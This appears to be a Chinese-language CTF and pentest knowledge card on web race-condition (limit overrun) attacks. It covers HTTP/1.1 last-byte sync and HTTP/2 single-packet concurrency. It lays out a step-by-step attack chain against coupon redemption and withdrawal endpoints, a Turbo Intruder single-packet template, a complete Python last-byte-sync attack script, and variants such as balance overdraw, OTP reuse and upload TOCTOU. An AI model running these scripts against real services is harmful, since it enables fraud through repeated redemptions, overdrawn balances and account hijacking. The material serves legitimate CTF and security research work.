---
title: 单包竞态（limit overrun）：last-byte sync 与 HTTP/2 单包并发
categories: ["web"]
topics:
  - 竞态条件
  - 单包攻击
  - HTTP/2 并发 stream
  - Turbo Intruder
  - TOCTOU
signals:
  - 同一毫秒内出现多个等价响应
  - 优惠券/礼品卡可重复核销
  - 提现或转账总额超过余额
  - 写接口响应时间极短（无锁、无事务）
  - 并发请求中部分返回业务错误
load_when: 题目出现"只能兑换一次/余额不足/只能领一次"的限制，且目标是单台服务器（无代理层）时，用本卡把请求压进同一个 TCP 包打穿竞态窗口。
---

> **适用版本**: HTTP/1.1（RFC 9112）与 HTTP/2（RFC 9113）；Burp Suite 2023.x+ / Turbo Intruder 2023+；Python 3.9+
> **最后更新**: 2026-12-06
> **覆盖**: sub-state 模型、HTTP/1.1 last-byte sync、HTTP/2 单 TCP 包多 stream、`gate`/`openGate`、并发上限估算、失败归因
> **边界**: 缓存投毒/欺骗与 Host 注入见 `web-race-cache-host.md`；HTTP/2 降级走私见 `web-http2-desync.md`

## 识别与 Triage

命中任意两条就按竞态打，而不是继续找注入：

- 业务存在"一次额度/一次余额"的**限值语义**，且限值由应用代码而非数据库约束保证。
- 端点响应极快（< 30ms），且没有明显分布式锁（`SETNX`/`NX PX`）迹象。
- 串行发送时第 2 次起返回"已使用/已领取/余额不足"。
- 端点自身会**改**数据库（修改类），而非追加型。
- 同一 cookie 并发总是串行（PHP 原生 session 锁），换两个 session 就并发成功。

```bash
# 1) 协议版本：只有 h2 才谈单包多 stream
curl -sI --http2 https://T/ | head -1; curl -sI --http1.1 https://T/ | head -1

# 2) 连接复用（keep-alive 才可能同包）
curl -sv --http1.1 https://T/a https://T/b 2>&1 | grep -E 'Re-using|Connected to'

# 3) 串行基线：同一请求连发 6 次
for i in $(seq 1 6); do curl -s -o /dev/null -w '%{http_code} %{time_total}\n' -X POST https://T/api/redeem -d 'code=X'; done

# 4) 裸并发（只证明有窗口，不证明同包）
seq 1 20 | xargs -P 20 -I{} curl -s -o /dev/null -w '%{http_code}\n' -X POST https://T/api/redeem -d 'code=X'

# 5) 粗测并发上限（找不到上限就没有窗口）
wrk -t1 -c50 -d5s https://T/ | tail -5

# 6) 是否有毫秒级时间字段可用于对齐
curl -sD - -o /dev/null https://T/api/redeem -d 'code=X' | grep -iE 'x-response-time|x-runtime|^date'
```

| 现象 | 推断 |
| --- | --- |
| 串行第 2 次拒绝、20 并发有 3 条成功 | 存在读-写窗口，需"同包"提高命中率 |
| 并发全 200 但库里只有 1 条 | 有唯一索引兜底，转打"有副作用但无唯一约束"的分支 |
| 同 session 全串行、换 session 成功 | PHP 原生 session 文件锁，必须换 session |
| 20 个请求只回 10 个响应 | `keepalive_requests`/中间层截断，降低批量 |

## 核心知识点

### 1. 竞态窗口：sub-state 才是目标

一个"查余额→扣款→写流水"的请求会经过若干**子状态**（sub-state）：读到 100、尚未写回 0。窗口通常 **1ms 量级**，比网络抖动小一两数量级。

```
T1: SELECT balance -> 100     # 两个请求读到同一 sub-state
T2: SELECT balance -> 100
T1/T2: UPDATE balance = 0; INSERT 提现流水   # 两次提现都成立
```

所以目标不是"发得快"，而是让 N 个请求在**服务端开始执行的第一毫秒**同时到达；`xargs -P`、线程池因调度抖动会把到达时间散到几十至几百毫秒。

### 2. HTTP/1.1：last-byte sync

服务端只在报文**完整**时才处理请求，于是把每个请求切成"躯干 + 尾部"：

1. 先发完整头 + 全部正文，只留最后一小段（把尾部压到几十字节，常见 20–30，保证 N 个尾部塞进**同一个 TCP 段**）；
2. 全部躯干发完后，把所有尾部一次性写出，让它们同包"同时完成"。

跨洲实测：中位 spread **4ms**、标准差 3ms —— 够打 10ms 级窗口，打不动 1ms 级。关键细节：必须同一条 keep-alive 连接；尾部不能是新请求的起始字节（那已是 pipelining 语义，服务端会提前处理）；Nagle 攒包对我们有利，若客户端设了 `TCP_NODELAY` 尾部会被拆成多包、同步失效。

### 3. HTTP/2：一个 TCP 包塞 20–30 个完整请求

HTTP/2 一条连接天然可并发多 stream，比 last-byte sync 更彻底：先把所有 HEADERS/DATA 发出，但**不给任何 stream 收尾**，最后用一个包发出全部收尾帧。

```
每个请求:
  无 body -> 发全部 HEADERS，不置 END_STREAM，扣下带 END_STREAM 的空 DATA 帧
  有 body -> 发 HEADERS + 除最后一字节外全部 DATA，扣下含最后一字节的 DATA 帧
  （别"发完 body 只不置 END_STREAM"：部分实现按 content-length 判结束，会提前处理）
预热: 等 100ms 确保前置帧发出 -> 关 TCP_NODELAY（靠 Nagle 攒包）-> 先发一个 PING
收尾: 一次性发出所有扣下的帧 = 单个 TCP 包 = 20~30 个请求同时 complete
```

实测：跨洲 30 个请求压进 **sub-1ms**，批内首末请求起始差中位 **1ms**、标准差 **0.3ms**（比 last-byte sync 强 4–10 倍）。真实漏洞复现中单包约 30 秒成功，last-byte sync 用了两小时以上。

副作用即探测器：某些服务器对**静态文件**不等请求结束就回响应，Turbo Intruder 会打出**负时间戳**（响应早于请求完成）——看到负值说明该路径静态直出，不适合做靶点。

### 4. `gate` / `openGate`

`engine.queue(req, gate='race1')` 只**排队**不发送，`engine.openGate('race1')` 才让同 gate 的请求一起发。正好实现"全部预发送、统一收尾"，因此模板必须 `concurrentConnections=1`——多连接直接破坏单包前提。

### 5. 并发上限：先算服务器能吃多少

| 层 | 配置项 | 影响 |
| --- | --- | --- |
| nginx | `worker_connections`（默认 512） | 单 worker 同时打开的连接数；乘 `worker_processes` 是总上限 |
| nginx | `keepalive_requests`（默认 1000） | 单连接最多处理多少请求，超了关连接，批量会丢响应 |
| PHP-FPM | `pm.max_children` | 同时执行的 PHP 进程数，超出排队 |
| Tomcat | `maxThreads`（默认 200） | 同时处理的请求线程数 |
| HTTP/2 | `SETTINGS_MAX_CONCURRENT_STREAMS` | 对端允许的并发 stream 数 |

用 `wrk -c N` 找吞吐拐点，把批量设成略小于拐点，而不是盲目 100。

### 6. 失败归因

| 后端行为 | 表现 | 结论 |
| --- | --- | --- |
| 非原子"读-改-写"（无事务） | 并发多条成功 | 可利用 |
| `SELECT ... FOR UPDATE` / 行锁 | 并发全部串行成功一次 | 换"读与写不在同一事务"的端点 |
| Redis `INCR`/`DECR` | 计数永远准确 | 计数不可打，改打"判断与扣减分离"处 |
| Redis `GET` 后 `SET` | 可超发 | 可用 |
| 唯一索引/幂等键 | 只落 1 条，其余报冲突 | 转打副作用（发券、发信、写文件） |

真实案例：GitLab 邮箱修改竞态 **CVE-2022-4037**（2023-01-04 在 15.7.2 修复），两个并发改邮箱请求会让确认信发到 A、正文 token 却对应 B，可劫持邀请与 OpenID 身份——它不是 limit overrun，而是单端点 sub-state 泄漏。

## 攻击链与解题流程

### Step 1：建立串行基线

**目的**：确认限值语义存在，且失败信息可区分"已用过"与"参数错"。

**命令**：

```bash
for i in 1 2 3; do curl -s -X POST https://T/api/coupon/redeem -b 'sess=...' -d 'code=CTF2026' -w ' <- %{http_code}\n'; sleep 0.3; done
```

**失败分支**：第 1 次就失败 → 券/额度失效，换账号；三次都成功 → 无限值，本题不是竞态。

### Step 2：定位"检查与动作分离"的端点

**目的**：确认窗口在服务端而非网关。

**命令**：

```bash
for i in $(seq 1 10); do curl -s -o /dev/null -w '%{time_total}\n' -X POST https://T/api/withdraw -d 'amount=100'; done | sort -n | tail -3
```

**失败分支**：耗时稳定 200ms+ → 大概率有分布式锁或串行队列，先按"失败归因"表判断，别调并发。

### Step 3：Turbo Intruder 发单包并测量

**目的**：把批量压进同一个 TCP 包，并确认服务端在同一毫秒看到它们。

**命令**（完整模板见脚本 1）：

```python
engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, engine=Engine.BURP2)
for i in xrange(20): engine.queue(target.req, gate='race1')
engine.openGate('race1')
```

**失败分支**：结果表里请求耗时差 > 50ms → 目标实际走 HTTP/1.1，改 `engine=Engine.BURP`（last-byte sync）；仍不行则查是否被 CDN 拆连接。

### Step 4：放大影响

**目的**：把"多成功一次"变成"多成功 N 次"或"绕过校验"。

**命令**：

```python
# 多端点碰撞：A 改状态、B 读状态；B 的延迟用服务端限速制造，不用客户端 sleep
engine.queue(change_email_req, gate='g1')
engine.queue(confirm_email_req, gate='g1')
engine.openGate('g1')
```

**失败分支**：两请求总是固定先后 → 先灌一批无关请求触发 `limit_req` 产生服务端排队，再发批量。

### Step 5：归因并换靶

**目的**：区分"窗口没打到"和"后端本来不允许并发"。

**命令**：

```bash
seq 1 10 | xargs -P 10 -I{} curl -s -o /dev/null -w '%{http_code}\n' -X POST https://T/api/x -b "sess=$RANDOM"
```

**失败分支**：换 session 后仍串行 → 有全局锁（`FOR UPDATE`/单线程队列），放弃该端点，回 Step 2 找其它写路径。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 经典 limit overrun | 优惠券、礼品卡、评分、试用次数 | 同一请求并发 20–30 份，命中即多次核销 |
| 余额/提现超发 | 检查余额与扣款不在同一事务 | 成功率取决于窗口与隔离级别 |
| OTP/验证码复用 | 校验接口不消费一次性凭证 | 一份 OTP 并发提交多笔交易 |
| 购物车库存超卖 | 先查库存再扣减 | `/cart/add` 并发，配合结算读旧价 |
| 上传后改名 TOCTOU | 落盘与扫描/改名分离 | 并发改名/覆盖绕过扫描再触发执行 |
| 单端点 sub-state | 一个请求内部经多个中间态 | 两个不同取值并发，看"发到 A 含 B 的 token" |
| 多端点碰撞 | 两个端点写同一对象 | 需不同到达时间，用服务端限速制造延迟 |
| 延迟型碰撞 | 后台批处理落库 | 无需同步，隔 20 分钟发两次也能复现 |
| 部分构造 | 对象分多条 SQL 创建 | 抢"密码为 null"的中间态，用空数组匹配 |
| 会话交换 | 自定义 session 处理器无锁 | 同 session 并发登录两个账号，抢 `session['user']` |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Burp + Turbo Intruder | 2023.x / 2023.8+ | 单包主力，`Engine.BURP2` 即单包实现 | Burp 需直连目标，别经上游代理 |
| Python | 3.9+ | 自写 last-byte sync、统计 | 仅标准库 |
| wrk / ab | 任意 | 粗测并发上限 | `wrk -t1 -c50` 找拐点 |
| Wireshark | 4.x | 验证收尾帧同包 | 过滤 `tcp.len>0` |

### 脚本 1：Turbo Intruder 单包模板

```python
def queueRequests(target, wordlists):
    # HTTP/2 用 BURP2（单包）；纯 H1.1 目标改 Engine.BURP（last-byte sync）
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,     # 单包前提：只能一条连接
                           requestsPerConnection=100,   # 配合 keepalive_requests
                           engine=Engine.BURP2)
    for i in xrange(20):
        engine.queue(target.req, gate='race1', label=str(i))
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
    if req.time is not None and req.time < 0:
        print('NEGATIVE TIMESTAMP -> static/cached endpoint: ' + req.request.url)
```

批量从 20 起试；一轮攻击后**必须换新券/新账号**，否则第二轮必然全失败（限值已被自己用掉）。

### 脚本 2：HTTP/1.1 last-byte sync（无 Burp 时兜底）

```python
#!/usr/bin/env python3
# 用法: python3 lbs.py HOST 443 /api/redeem 20 'code=CTF2026'
import asyncio, ssl, sys, time, collections

HOST, PORT, PATH, N, BODY = sys.argv[1], int(sys.argv[2]), sys.argv[3], int(sys.argv[4]), sys.argv[5]
TAIL = 8   # 扣留的尾部字节数，8~30 之间调小更易同包

def build(i):
    return (f"POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(BODY)}\r\nConnection: keep-alive\r\n\r\n{BODY}"
            f"#{i:04d}").encode()

async def main():
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    r, w = await asyncio.open_connection(HOST, PORT, ssl=ctx, server_hostname=HOST)
    reqs = [build(i) for i in range(N)]
    for req in reqs: w.write(req[:-TAIL])          # 1) 先发所有躯干
    await w.drain(); await asyncio.sleep(0.2)
    w.write(b"".join(req[-TAIL:] for req in reqs)) # 2) 一次性写出所有尾部
    await w.drain()

    codes, stamps = [], []
    try:
        while len(codes) < N:
            head = await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), timeout=5)
            stamps.append(time.time()); codes.append(head.split(b" ")[1].decode(errors="replace"))
            for line in head.split(b"\r\n"):
                if line.lower().startswith(b"content-length:"):
                    await r.readexactly(int(line.split(b":")[1])); break
    except asyncio.TimeoutError:
        pass
    w.close()
    buckets = collections.Counter(int(t * 1000) for t in stamps)
    print("codes:", collections.Counter(codes))
    if stamps:
        print(f"spread: {(max(stamps)-min(stamps))*1000:.1f}ms  max-same-ms: {max(buckets.values())}")

asyncio.run(main())
```

`spread` 远大于 5ms 或 `max-same-ms` 只有 1–2 → 尾部没有同包：做连接预热、减小 `TAIL`、确认中间没有代理。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用多线程/`xargs -P` 当并发 | 20 个请求散布数百毫秒 | 看响应时间戳，跨度 > 50ms 即无效 |
| 开了多个 `concurrentConnections` | 单包退化成普通并发 | 配置必须为 1；Wireshark 看收尾帧同包 |
| 只打一轮就判"不可利用" | 低命中率被当成无漏洞 | 重复 20–50 轮，统计成功轮数 |
| 攻击后复用凭证 | 后续全失败，误判"修复了" | 每轮换账号/换券，记录基线 |
| 以为同 session 能并发 | 全部串行 | PHP 原生 session 有文件锁，换两个 session 复测 |
| 忽略连接预热 | 请求被路由到不同后端 | 同连接先发 2–3 个无害请求 |
| 把静态文件当靶点 | 负时间戳、响应早于请求 | 看到负值立刻换动态端点 |
| 批量盲目设 100+ | 响应缺失、连接被关 | 结合 `keepalive_requests`/`maxThreads` 降到 20–30 |
| 有 CDN 的目标上打 | 请求被边缘节点拆到不同源站连接 | 先看 `cf-ray`/`x-cache`，有则先找源站 |
| 只看状态码不看副作用 | 200 但没多扣/多发 | 对比余额、券状态、邮件封数 |

## 进阶方向

- **把单包做成探测**：把"20 并发 + 计时统计"封装成一次性判定脚本，先扫全站写接口再细打。
- **服务端限速当延迟器**：用 `limit_req` 触发排队，在单包内实现"可控到达时间"，解决多端点碰撞。
- **TLS 记录层单包**：把请求压进单个 TLS record，可穿透不理解 TLS 的 SOCKS 代理（PortSwigger 提出的方向）。
- **部分构造攻击**：抢"对象创建到字段写入之间"的中间态，需构造让哈希函数返回 null 的输入。
- **窗口宽度估计**：用递增并发测成功率拐点，作为窗口宽度上界，判断真实网络下的可复现性。

## 参考来源

1. PortSwigger Research, *Smashing the state machine: the true potential of web race conditions*（James Kettle, 2023-08）— 单包原理、4ms/1ms 抖动实测、sub-state 方法论，https://portswigger.net/research/smashing-the-state-machine （访问于 2026-12-06）
2. PortSwigger Turbo Intruder 官方模板 `race-single-packet-attack.py` — `Engine.BURP2` + `gate`/`openGate` 权威写法，https://github.com/PortSwigger/turbo-intruder/blob/master/resources/examples/race-single-packet-attack.py （访问于 2026-12-06）
3. PortSwigger Web Security Academy, *Race conditions*（limit overrun / multi-endpoint / single-endpoint / partial construction 实验），https://portswigger.net/web-security/race-conditions （访问于 2026-12-06）
4. Turbo Intruder 仓库（`SpikeEngine.kt`/`SpikeConnection.kt` 为单包参考实现），https://github.com/PortSwigger/turbo-intruder （访问于 2026-12-06）
5. Van Goethem et al., *Timeless Timing Attacks*（USENIX Security 2020）— 两个 HTTP/2 请求塞进一个 TCP 包比较响应顺序，单包思想来源，https://www.usenix.org/conference/usenixsecurity20/presentation/van-goethem （访问于 2026-12-06）
6. RFC 9113, *HTTP/2*（stream 并发、END_STREAM、SETTINGS_MAX_CONCURRENT_STREAMS），https://www.rfc-editor.org/rfc/rfc9113.html （访问于 2026-12-06）
7. nginx 文档 `ngx_core_module`（`worker_connections` 语义），https://nginx.org/en/docs/ngx_core_module.html （访问于 2026-12-06）
8. PHP 手册, *PHP-FPM 配置*（`pm.max_children` 与实际并发上限），https://www.php.net/manual/en/install.fpm.configuration.php （访问于 2026-12-06）
9. Apache Tomcat 文档, *HTTP Connector*（`maxThreads` 默认 200、`acceptCount`），https://tomcat.apache.org/tomcat-9.0-doc/config/http.html （访问于 2026-12-06）
